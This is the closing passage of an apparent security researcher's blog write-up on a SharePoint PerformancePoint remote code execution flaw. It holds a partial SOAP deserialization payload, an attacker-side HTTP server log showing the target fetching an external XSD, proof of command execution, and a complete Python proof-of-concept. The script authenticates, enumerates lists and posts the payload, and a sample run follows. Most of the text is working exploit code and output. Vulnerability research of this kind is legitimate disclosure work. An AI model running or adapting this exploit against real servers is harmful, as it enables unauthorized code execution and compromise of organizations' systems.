Tehj/W7l94/dB76r7r+Lqx4b8e3qO6Cyo7x393N6Wy6NFcsJkKPv4eO9ki+Bfk6NNv2ZzLQyh/TR8bPts4iA0a19AzuUNyOf32P4UnsOJm5RJPB73b3eHT5Lh2+Ev/x7ZTEqc2i2vSol5kEVg2j4xDqkcbAQeXRn4gsXOeUCp1pK9rdLloNFCBk8XHPWP1QK7jJ8dgfk2Qu9ivQLl7v3tky2C/Y7GyZHewX7HZO7WwsXjaO9kXLjhPy+I1uZR1ucZGPz1aeRNY8SuPghufC5j93XnxS09AkJ2b79OxzfbLdyf98eP/4HQq/OK+UVAAA=&lt;/CompressedDataTable&gt;
&lt;/ExcelDataSet&gt;</CustomData>
        <Location ItemUrl="/Lists/test/1_.000" ></Location>
      </dataSource>
    </GetDatabaseNamesFromDataSource>
  </soap:Body>
</soap:Envelope>
```

In my http.server serving the external XSD:

```
➜  aa python3 -m http.server
Serving HTTP on 0.0.0.0 port 8000 (http://0.0.0.0:8000/) ...
10.2.10.30 - - [15/Aug/2026 19:01:40] "GET /pwned1337.xsd HTTP/1.1" 200 -
```

I got the request!! Let’s see if it executed correctly:

```
C:\Users\sp_web\AppData>type pwned.txt
lab\sp_web
```

:D

## PoC || GTFO

This is a simple python script that wrap ups everything:

```python
#!/usr/bin/env python3

import argparse
import requests
from requests_ntlm import HttpNtlmAuth

def createSession(domain, user, pwd):
    session = requests.Session()
    session.auth = HttpNtlmAuth(domain + "\\" + user, pwd)
    return session

def enumerateLists(session, url):
    lists = session.get(url + "/_api/web/lists?$select=Id,Title,RootFolder/ServerRelativeUrl&$expand=RootFolder", headers={"Accept" : "application/json;odata=nometadata"}).json()
    urls = []
    for item in lists["value"]:
        url = item["RootFolder"]["ServerRelativeUrl"]
        if url.startswith("/Lists/"):
            urls.append(url[7:])
    return(urls)

def findItem(session, url, lists):
    for current in lists:
        info = session.get(url + "/_api/web/lists/getbytitle('" + current + "')?$select=Id,Title,ItemCount,RootFolder/ServerRelativeUrl&$expand=RootFolder", headers={"Accept" : "application/json;odata=nometadata"}).json()
        if info["ItemCount"] > 0:
            items = session.get(url + "/_api/web/lists(guid'" + info["Id"] + "')/items?$select=Id,GUID,Title,ContentTypeId,FileRef", headers={"Accept" : "application/json;odata=nometadata"}).json()
            return items["value"][0]["FileRef"]
    return -1

def exploit(session, url, payload, item):
    pwn = f'''<?xml version="1.0" encoding="utf-8"?>
<soap:Envelope xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xmlns:xsd="http://www.w3.org/2001/XMLSchema" xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">
  <soap:Body>
    <GetDatabaseNamesFromDataSource xmlns="https://www.microsoft.com/performancepoint/scorecards">
      <dataSource SourceName="ExcelWorkbook" ReadOnly="false" >
        <CustomData>&lt;ExcelDataSet DataTable-CaseSensitive=&quot;false&quot; runat=&quot;server&quot;&gt;
&lt;CompressedDataTable&gt;{payload}&lt;/CompressedDataTable&gt;
&lt;/ExcelDataSet&gt;</CustomData>
        <Location ItemUrl="{item}" ></Location>
      </dataSource>
    </GetDatabaseNamesFromDataSource>
  </soap:Body>
</soap:Envelope>'''

    kaboom = session.post(url + "/_vti_bin/PPS/PPSAuthoringService.asmx", headers={"Content-Type": "text/xml; charset=utf-8", "SOAPAction" : '"https://www.microsoft.com/performancepoint/scorecards/GetDatabaseNamesFromDataSource"'}, data=pwn)
    if kaboom.status_code == 200:
        print("[+] Seems like it worked!")
    else:
        print("[!] Error! Something failed!")

def main():
    print("\t\t\t-=[ SharePoint RCE (before KB5002870)- @TheXC3LL ]=-\n\n")
    parser = argparse.ArgumentParser(add_help=True, description="Proof of Concept for Sharepoint RCE")
    parser.add_argument("-domain", action="store", help="User Domain")
    parser.add_argument("-user", action="store", help="Username")
    parser.add_argument("-password", action="store", help="Password")
    parser.add_argument("-url", action="store", help="Target URL")
    parser.add_argument("-payload", action="store", help="File containing the payload")
    options = parser.parse_args()

    if not options.domain or not options.user or not options.password or not options.url or not options.payload:
        print("[!] Error!! Check syntax!")
        exit(-1)

    session = createSession(options.domain, options.user, options.password)
    print("[*] Enumerating Lists...")
    lists = enumerateLists(session, options.url)
    print("[+] Found a total of " + str(len(lists)) + " Lists!")
    print("[*] Trying to find an Item inside the Lists")
    item = findItem(session, options.url, lists)
    if item == -1:
        print("[!] Error! Could not find a Item. Maybe you can create one manually!")
        exit(-3)
    print("[+] Found Item! (" + item + ")")
    print("[*] Attempting to exploit it!")
    with open(options.payload, "r") as file:
        payload = file.read()
    exploit(session, options.url, payload, item)

if __name__ == "__main__":
    main()
```

Example:

```
➜  sharepoint python3 poc.py -domain LAB -user sp_user -password Us3r_us3r -url http://portal.lab.local -payload payload.b64
			-=[ SharePoint RCE (before KB5002870)- @TheXC3LL ]=-


[*] Enumerating Lists...
[+] Found a total of 4 Lists!
[*] Trying to find an Item inside the Lists
[+] Found Item! (/Lists/test/1_.000)
[*] Attempting to exploit it!
[+] Seems like it worked!
```

## EoF

As usual, feel free to give us feedback at our twitter @AdeptsOf0xCC (although I lost the password and can’t access to the account anymore:D so as alternative use [@TheXC3LL](https://twitter.com/TheXC3LL)).

updated_at 20-12-2026
